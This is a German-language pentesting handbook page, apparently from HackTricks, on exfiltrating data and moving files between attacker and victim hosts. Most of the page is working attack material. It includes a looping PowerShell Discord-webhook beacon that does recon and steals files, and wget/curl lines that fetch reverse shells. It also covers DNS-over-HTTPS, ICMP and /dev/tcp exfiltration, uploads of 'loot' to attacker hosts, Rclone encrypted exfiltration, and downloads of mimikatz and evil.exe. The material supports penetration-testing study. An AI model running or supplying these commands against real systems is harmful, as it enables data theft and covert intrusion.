# <span class="translation-source-anchor" id="exfiltration"></span>Datenexfiltration

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Ein durchgängiges Beispiel für das Bereitstellen erbeuteter Daten in `C:\Users\Public` und deren Exfiltration mit Rclone, um legitime Backups nachzuahmen, finden Sie im folgenden Ablauf.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Häufig freigegebene Domains zur Exfiltration von Informationen

Sehen Sie unter [https://lots-project.com/](https://lots-project.com/) nach, um häufig freigegebene Domains zu finden, die sich missbrauchen lassen.

## <span class="translation-source-anchor" id="copypaste-base64"></span>Base64 kopieren\&einfügen

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Dateien hochladen

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer, der GET- und POST-Anfragen (einschließlich Headern) ausgibt**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Python-Modul [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### **HTTPS-Server**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Wenn die Egress-Kontrollen auf die Überprüfung von klassischem **TCP/443** abgestimmt, bei **UDP/443** jedoch großzügig sind, kann die erzwungene Verwendung von **HTTP/3** die Übertragung statt über TLS-over-TCP über **QUIC** leiten. Der Endpunkt des Angreifers muss HTTP/3 nativ unterstützen (zum Beispiel einen Reverse-Proxy oder Upload-Endpunkt, der bereits `Alt-Svc: h3` ankündigt).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Eine Forschungsarbeit aus dem Jahr 2025 (QUIC-Exfil) ergab, dass QUICs verschlüsselte Header und dynamische Adressänderungen die Erkennung von Exfiltration auf Firewall-Ebene erschweren können – stärker als bei TLS- oder DNS-basierten Kanälen, und demonstrierte eine Methode mit serverseitig bevorzugter Adresse, die Exfiltration als serverseitige Verbindungsmigration tarnt.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Uploads in Objektspeicher mit vorab signierten URLs oder Delegierung

Wenn Sie eine kurzlebige **signierte URL** erstellen oder erhalten können, benötigt das Opfer lediglich einen gewöhnlichen HTTPS-Client. Dadurch müssen auf dem Host weder Cloud-SDKs noch langlebige Zugangsdaten installiert werden.<sup>[[8]](#references)</sup> Außerdem kann sich der Datenverkehr in den üblichen Objektspeicher-Datenverkehr einfügen.

**Linux / macOS (vorab signiertes AWS-S3-`PUT`)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (vorab signiertes AWS-S3-`PUT`)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Azure-Blob-SAS-URL**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- Vorsignierte URLs / SAS-Token beschränken üblicherweise den **Pfad**, die **HTTP-Methode** und den **Ablaufzeitpunkt**.<sup>[[8]](#references)[[10]](#references)</sup>
- Für Azure Blob `Put Blob` ist `x-ms-blob-type: BlockBlob` obligatorisch.<sup>[[10]](#references)</sup>
- Dieses Muster funktioniert gut mit `curl`, `Invoke-WebRequest` oder jedem benutzerdefinierten Implantat, das einen rohen HTTPS-`PUT`-Aufruf senden kann.

### goshs

[goshs](https://github.com/patrickhener/goshs) ist ein Ersatz für `python3 -m http.server` in Form einer einzelnen Binärdatei.<sup>[[4]](#references)</sup>
Es unterstützt Upload, Download, WebDAV, SFTP, SMB, TLS, Authentifizierung, Freigabelinks und OOB-Kollaborationsfunktionen (DNS, SMTP, NTLM-Hash-Erfassung).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhooks (Discord/Slack/Teams) für C2 und Datenexfiltration

Webhooks sind HTTPS-Endpunkte, die nur Schreibzugriffe erlauben, JSON und optionale Dateiteile akzeptieren. Sie sind häufig für vertrauenswürdige SaaS-Domains zugelassen und erfordern keine OAuth-/API-Schlüssel, wodurch sie sich für Beaconing und Exfiltration mit geringem Aufwand eignen.<sup>[[5]](#references)[[6]](#references)</sup>

Wichtige Konzepte:
- Endpunkt: Discord verwendet https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data mit einem Teil namens payload_json, der {"content":"..."} enthält, und optionalen Dateiteilen namens file.
- Ablaufmuster für Operatoren: regelmäßiger Beacon -> Verzeichnisaufklärung -> gezielte Dateiexfiltration -> Aufklärungs-Dump -> warten. HTTP 204 NoContent/200 OK bestätigt die Zustellung.

PowerShell-PoC (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Ähnliche Muster gelten für andere Kollaborationsplattformen (Slack/Teams), wenn deren eingehende Webhooks verwendet werden; URL und JSON-Schema entsprechend anpassen.
- Informationen zur DFIR-Analyse von Discord-Desktop-Cache-Artefakten und zur Wiederherstellung von Webhooks/API finden Sie auf der zugehörigen Seite unten.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Datei-Upload über die Telegram Bot API

Bereitgestellte Dateien können archiviert und über HTTPS mit der Methode `sendDocument` der Bot API an einen Telegram-Chat gesendet werden. Im zitierten Fall wurde dieser Kanal zur Exfiltration von Archiven verwendet.<sup>[[16]](#references)[[17]](#references)</sup>

Der Absender benötigt ein gültiges Bot-Token und einen Ziel-Chat, in dem der Bot Nachrichten senden kann. Gib den Chat als `chat_id` und das lokale Archiv als Feld `document` vom Typ multipart/form-data an. Die gehostete API begrenzt Dokumente derzeit auf 50 MB. Prüfe das JSON-Feld `ok`, um zwischen Erfolg und einem API-Fehler zu unterscheiden.<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Registry-Artefakte als Rückkanal

Wenn Code bereits in einem Build- oder Dokumentations-Worker ausgeführt wird und sich bei einer Paket-Registry authentifizieren kann, kann die Registry selbst als Rückkanal dienen. In den GemStuffer-Beispielen erstellte eine Payload ein **neues Gem** mit abgerufenen Antwortdateien und versuchte, es über RubyGems' `/api/v1/gems` hochzuladen; eine andere schrieb die abgerufene Antwort in `README.md`, entfernte ihren `.yardopts`-Loader, und versuchte, eine **neue Version desselben Gems** zu veröffentlichen. Dies unterscheidet sich von einem Hook zur Installationszeit und erfordert gültige Veröffentlichungszugangsdaten sowie ausgehenden Zugriff auf die Registry.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Eine zweite Variante nutzte die **Webhook-Konfiguration der Registry als Speicher**, nicht als ausgehenden Callback. Sie komprimierte eine Antwort mit zlib, codierte sie mit URL-sicherem Base64, entfernte das Padding und teilte sie in nummerierte URL-Segmente mit jeweils höchstens 220 Zeichen auf. Mit einem Schlüssel, der Webhooks verwalten darf, akzeptiert `POST /api/v1/web_hooks` die Felder `gem_name` und `url`; `GET /api/v1/web_hooks.json` listet die für dieses Konto gespeicherten URLs auf. Nummerierte Segmente und eine Endmarkierung ermöglichen es einem autorisierten Leser, die Daten wiederherzustellen. Der Host `example.com` im Beispiel war lediglich ein Platzhalter im gespeicherten Wert und kein Beleg für einen funktionierenden C2-Endpunkt oder eine erfolgreiche Übertragung.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Beim anfänglichen [Ausführungspfad von YARD `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds) kommt der Registry-Kanal allenfalls nach der Ausführung infrage. Ein erfolgreicher `POST` oder ein späteres lesbares Artefakt muss separat beobachtet werden; die zitierten Beispiele zeigen hauptsächlich Veröffentlichungs- und Registrierungsversuche.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Windows-Registrierungswerte für Staging und Rückgabe

Bei Codeausführung auf einem Windows-Host und der Berechtigung, einen HKLM-Schlüssel zu beschreiben, lassen sich Dateiinhalte statt in separaten Dateien in `REG_SZ`-Werten zwischenlagern. Im beschriebenen Arbeitsablauf wählte PowerShell bis zu 40 Dateien anhand von Erweiterung und Größe aus, kodierte sie mit Base64 und speicherte jeden ursprünglichen Pfad sowie den kodierten Inhalt in einem nummerierten Wert unter `HKLM:\SOFTWARE`. Außerdem schrieb es einen Zählerwert. Das ist **lokales Staging**, keine Exfiltration durch die Registry selbst; der Bericht beschreibt separate SMB-Kopien und einen HTTP-Upload.<sup>[[15]](#references)</sup>

Derselbe Bericht beschreibt einen separaten Versuch, Sicherungsanmeldedaten abzurufen, der über DCOM/CIM ausgeführt wurde und Remote Registry nutzte, um Ergebnisse aus `HKLM\SOFTWARE\VC31` zurückzugeben. Der Ausgang war unbekannt. Das abgekürzte Beispiel unten veranschaulicht das Staging-Muster für Finanzdateien, nicht den zuvor beschriebenen Rückgabepfad.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Die Wertnamen sind beliebig. Bei diesem Muster wird der Zähler **vor** der Prüfung der kodierten Größe erhöht. Das beschriebene Skript unterdrückte außerdem Schreibfehler. Daher zählt `FINCOUNT` die berücksichtigten Dateien, nicht unbedingt die geschriebenen Werte. Prüfe, welche Werte tatsächlich vorhanden sind.<sup>[[15]](#references)</sup> Für einen anderen Rückgabepfad: siehe [Impacket: WMI-Ausgabe abrufen](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (Exfiltration in Cloud-/Objektspeicher)

Moderne Angreifer **lagern Beute oft lokal zwischen** und nutzen anschließend [Rclone](https://rclone.org/), damit die Übertragung wie ein gewöhnlicher Sicherungs- oder Synchronisierungsauftrag aussieht. Ein praktikables Muster ist:

1. Ein gewöhnliches Remote-Ziel (`s3`, `webdav`, `drive`, `mega`, ...)
2. Ein `crypt`-Wrapper, damit **Inhalte und Dateinamen clientseitig verschlüsselt werden**
3. Optional ein `chunker`-Wrapper, wenn der Anbieter die Objektgröße begrenzt oder kleinere Upload-Einheiten gewünscht sind

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` kann sowohl Dateiinhalte als auch Dateinamen verschlüsseln.<sup>[[3]](#references)</sup>
- `chunker` teilt große Dateien transparent auf und setzt sie beim Herunterladen wieder zusammen.<sup>[[11]](#references)</sup>
- `rclone.conf` speichert `crypt`-Geheimnisse in **verschleierter** Form, bietet aber keinen starken Schutz im Ruhezustand.<sup>[[3]](#references)</sup> Bei kurzlebigen Operationen solltest du eine eigens dafür vorgesehene temporäre Konfigurationsdatei verwenden und sie anschließend entfernen. Wenn du sie länger aufbewahren musst, solltest du eine verschlüsselte Konfigurationsverwaltung (`RCLONE_CONFIG_PASS` / `--password-command`) einer ungeschützten `rclone.conf` auf der Festplatte vorziehen.<sup>[[11]](#references)</sup>
- Wenn das Ziel bereits **OneDrive**, **Google Drive** oder **Dropbox** synchronisiert, können die Daten in das synchronisierte Verzeichnis kopiert werden. So lässt sich ein bereits genehmigter Client nutzen, statt eine neue Übertragungsdatei abzulegen.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### FTP-Server (Python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### FTP-Server (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### FTP-Server (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>**Windows** -Client

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali als Server

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Oder erstelle eine SMB-Freigabe **mit Samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) ist eine Alternative in Form einer einzelnen Binärdatei, die Dateien über SMB bereitstellt und NTLM-Hashes von verbindenden Clients erfasst.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

Der Angreifer muss SSHd ausführen.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Wenn das Opfer SSH verwendet, kann der Angreifer ein Verzeichnis des Opfers beim Angreifer einhängen.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Datei vom Opfer herunterladen

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Datei zum Opfer hochladen

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

dank **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS über HTTPS (DoH)

Wenn klassisches DNS über UDP/53 viel Verkehr erzeugt oder blockiert wird, ausgehendes HTTPS aber allgemein erlaubt ist, lässt sich das übliche Muster zur Exfiltration über DNS-Labels in **DoH** -Anfragen an einen öffentlichen Resolver einbetten. Halte jedes Label deutlich unter dem DNS-Limit von 63 Byte und verwende ein DNS-taugliches Alphabet wie Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Sortiere auf dem autoritativen DNS-Server für `exf.attacker.tld` die Abfragen nach dem numerischen Präfix und setze den Base32-Datenstrom wieder zusammen. So bleibt die Übertragung in HTTPS zum Resolver eingebettet, statt klassisches DNS über UDP/53 zu verwenden.<sup>[[2]](#references)</sup>

Werkzeuge für vollständige bidirektionale DNS-Tunnel (`iodine`, `dnscat2` usw.) findest du auf [der Tunneling-Seite](tunneling-and-port-forwarding.md).

## **SMTP**

Wenn du Daten an einen SMTP-Server senden kannst, kannst du mit Python einen SMTP-Server zum Empfangen der Daten erstellen:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) kann einen schnellen SMTP-Server starten, um bei OOB-Exfiltrationsszenarien E-Mail-Callbacks abzufangen.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Empfangene E-Mails und Callbacks werden direkt in der Terminalausgabe angezeigt.
Kann für eine vollständige OOB-Abdeckung mit dem DNS-Callback-Server kombiniert werden:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Standardmäßig unter XP und 2003 (bei anderen muss es während der Installation explizit hinzugefügt werden)

Unter Kali den **TFTP-Server starten**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**TFTP-Server in Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Auf dem **Opfer** eine Verbindung zum Kali-Server herstellen:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Eine Datei mit einem PHP-Einzeiler herunterladen:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Opfer**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Das Programm `debug.exe` ermöglicht nicht nur die Untersuchung von Binärdateien, sondern bietet auch die **Möglichkeit, sie aus Hexadezimaldaten neu zu erstellen**. Das bedeutet, dass `debug.exe` die Binärdatei erzeugen kann, wenn man die Hexadezimaldaten einer Binärdatei bereitstellt. Es ist jedoch wichtig zu beachten, dass debug.exe eine **Beschränkung auf Dateien mit einer Größe von bis zu 64 KB** hat.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Füge den Text anschließend per Copy-and-paste in die Windows-Shell ein. Daraufhin wird eine Datei namens nc.exe erstellt.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Dateien nach Windows übertragen](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Öffentlicher Google-DNS – DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone-Backend `crypt`](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord als C2 und die zurückgelassenen Cache-Artefakte](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord-Webhooks – Webhook ausführen](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord Forensic Suite (Cache-Parser)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Objekte mit vorab signierten URLs hochladen – Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Ausnutzen der Server Preferred Address-Funktion von QUIC für Datenexfiltrationsangriffe](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (REST-API) – Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Rclone-Dokumentation](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – Untersuchung von RubyGems und RubyDoc](https://www.rubyhack.ai/)
- [13] [JFrog Security Research – Analyse von GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org-API – Gem- und Webhook-Methoden](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM trifft europäische Schulen](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin – Gorbag: Orks an der Grenze (Whitepaper)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [ESET Research – Gorbag: Orks an der Grenze sammeln Informationen aus der Ukraine](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
